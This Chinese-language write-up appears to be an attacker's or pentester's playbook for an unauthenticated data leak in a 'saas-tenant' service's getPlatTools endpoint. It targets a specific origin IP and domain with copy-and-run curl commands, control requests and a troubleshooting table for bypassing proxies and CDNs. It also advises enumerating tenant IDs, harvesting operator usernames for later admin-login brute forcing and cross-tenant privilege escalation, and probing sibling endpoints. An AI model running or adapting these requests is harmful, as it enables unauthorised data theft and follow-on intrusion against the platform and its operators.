# saas-tenant /tenantplat/getPlatTools 零鉴权读运营平台工具配置

## 一句话
`saas-tenant` 微服务的 `/api/saas-tenant/tenantplat/getPlatTools` 落在网关鉴权**精确路径白名单**里但未做身份校验，只凭一个 body 参数 `tenantPlatId` 就返回该租户平台的全部工具配置（含 `creatorUsername` 运营账号名、`tenantId`、内部 `id`）。

## 前置条件
- 能访问主站或其源站（本例 `https://154.38.110.196:58443`，用 `Host`/`Origin-Domain` 钉主站域名）。
- **零凭据**：不需要 Cookie、不需要 `Saas-Auth`、不需要 `Authorization`，连 Basic 客户端标识都不用。
- `curl --noproxy '*'` 直连；平台/本机代理会改写响应，是本类目标最常见的假阴性来源。
- 串行间隔 ≥1.5s，别并发。

## 请求（照抄能跑）
```bash
H='v9bhj97.59563265.com'          # 换目标主站域名
O='https://154.38.110.196:58443'  # 换源站 IP:端口（或直接用主站域名）

# ① 主证据
curl -sS -k --noproxy '*' \
  -H "Host: $H" \
  -H "Origin-Domain: $H" \
  -H 'Content-Type: application/json;charset=UTF-8' \
  -X POST --data-binary '{"tenantPlatId":80}' \
  "$O/api/saas-tenant/tenantplat/getPlatTools" \
  -w '\n[http=%{http_code} size=%{size_download}]\n'
```

期望：`HTTP 200`，body 形如
```json
{"code":200,"success":true,"data":[
  {"id":"347055","tenantId":1007,"tenantPlatId":80,"creatorId":2633,
   "creatorUsername":"<运营账号>","toolName":"...","iosLink":"https://...","androidLink":"https://..."},
  ...
]}
```

## 必做两条对照（否则结论不成立）
```bash
# ② 参数层对照：body 为空 → 200/73B，证明请求已穿过鉴权过滤器、进入应用层参数校验
curl -sS -k --noproxy '*' -H "Host: $H" -H "Origin-Domain: $H" \
  -H 'Content-Type: application/json;charset=UTF-8' -X POST --data-binary '{}' \
  "$O/api/saas-tenant/tenantplat/getPlatTools"
# 期望 {"code":400,"success":false,"data":{},"msg":"商户平台ID不能为空"}

# ③ 同服务路径级对照：随机路径应仍需令牌，证明是"精确白名单挂漏"而非全局放行
curl -sS -k --noproxy '*' -H "Host: $H" -H "Origin-Domain: $H" \
  -H 'Content-Type: application/json;charset=UTF-8' -X POST --data-binary '{}' \
  "$O/api/saas-tenant/tenantplat/__probe66799"
# 期望 64B {"msg":"缺失令牌,鉴权失败","code":10001,"success":false}
```

三条同时成立才算命中：① 有真实业务数据，② 空参走参数校验，③ 兄弟路径仍被鉴权拦。

## 参数名怎么来的
- 空 body 的错误文案「商户平台ID不能为空」已经点明存在必填键，但**不告诉你键名**；键名是 `tenantPlatId`。
- 可从主站 H5/后台前端 bundle 里 grep `tenantPlatId` / `getPlatTools` 反推，或对疑似 DTO 做整型/字符串类型错配试探（false/true/[] 与 0 的报错差异）定位。
- 拿到 `tenantPlatId` 后可小步遍历（1..N，间隔 ≥2s）；每个值对应一个租户平台，返回的 `tenantId` + `creatorId` + `creatorUsername` 可直接建立"平台↔运营账号"映射。

## 判据与产出价值
- 泄露字段：`id` / `tenantId` / `tenantPlatId` / `creatorId` / `creatorUsername`（运营账号名）/ `toolName` / `iosLink` / `androidLink`。
- 价值：把"只知道缺参返 73B"的白名单缺口坐实为**真实数据泄露**；`creatorUsername` 是后台运营账号枚举的第一手字典，`tenantId/tenantPlatId` 是后续多租户越权、后台登录爆破、租户切换类测试的必需键。
- 只读取配置，无写入副作用。

## 常见失败原因
| 现象 | 原因 / 处置 |
|---|---|
| 返回代理页 / 200 但内容不是 JSON | 走了 HTTP 代理或 CDN。加 `--noproxy '*'`，用源站 IP:端口 + `Host` 直连 |
| `59B「非法请求」` | 漏了 `Origin-Domain: <主站域名>` 头 |
| `{"msg":"缺失令牌,鉴权失败","code":10001}` | 路径拼错（注意是 `/api/saas-tenant/tenantplat/getPlatTools`，大小写敏感），或目标版本已补白名单 |
| 200 但 `data:[]` | `tenantPlatId` 不存在/该租户无工具配置；换值再试，别当阴性 |
| 403/404/HTML 拦截页 | 打到了主站 CDN 而非源站；换源站 IP:端口直连，或降低速率 |
| TLS 握手被掐断 | 边缘常强制 TLS1.2：`--tlsv1.2 --tls-max 1.2`（python 用 `ssl_maximum_version=TLSv1.2`） |

## 同族排查清单（同上前缀一起打）
`/api/saas-tenant/tenantplat/` 下同类命名（`get*`、`list*`、`page*`、`query*`）逐个零令牌试；本缺口属**精确路径白名单**型，同前缀其余路径大概率仍回 10001，逐个验证不要推断。